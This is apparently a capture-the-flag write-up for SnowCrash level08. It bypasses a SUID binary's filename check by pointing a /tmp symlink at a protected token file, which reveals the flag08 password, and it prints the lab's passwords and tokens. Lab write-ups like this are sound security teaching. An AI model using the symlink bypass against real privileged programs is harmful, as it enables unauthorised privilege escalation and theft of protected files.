# Abstract
```shell
level08@SnowCrash:~$ ln -s /home/user/level08/token /tmp/link
level08@SnowCrash:~$ ./level08 /tmp/link
quif5eloekouj29ke0vouxean
level08@SnowCrash:~$ su flag08
Password: 
Don't forget to launch getflag !
flag08@SnowCrash:~$ getflag
Check flag.Here is your token : 25749xKZ8L7DkSCwJkT9dyv6f
```

***

# Steps

## Initial indications

Upon login we find two files in the home directory of the user _level08_

```shell
level08@SnowCrash:~$ ls -l
total 16
-rwsr-s---+ 1 flag08 level08 8617 Mar  5  2016 level08
-rw-------  1 flag08 flag08    26 Mar  5  2016 token
```
Running the executable `level08`, which has the SUID bit set from _flag08_, reveals that it takes the path to a file as a command line argument. Unfortunately doing so with our `token` file and `ltrace` shows us that a `strstr` call takes the path and looks for "token" in it and exits once it finds it. 
```shell
level08@SnowCrash:~$ ltrace ./level08 token
__libc_start_main(0x8048554, 2, 0xbffff7d4, 0x80486b0, 0x8048720 <unfinished ...>
strstr("token", "token")                                                                                = "token"
printf("You may not access '%s'\n", "token"You may not access 'token'
)                                                                                                       = 27 
exit(1 <unfinished ...>
+++ exited (status 1) +++
```
## Redirect through link

Creating a simple symbolic link to our token file should do the trick!
```shell
ln -s /home/user/level08/token /tmp/link
```
Running the executable with the new file gives us the password for _flag08_ where we can run `getflag`.
```shell
level08@SnowCrash:~$ ./level08 /tmp/link
quif5eloekouj29ke0vouxean
level08@SnowCrash:~$ su flag08
Password: 
Don't forget to launch getflag !
flag08@SnowCrash:~$ getflag
Check flag.Here is your token : 25749xKZ8L7DkSCwJkT9dyv6f
```

***

# Sources

***

# Appendix
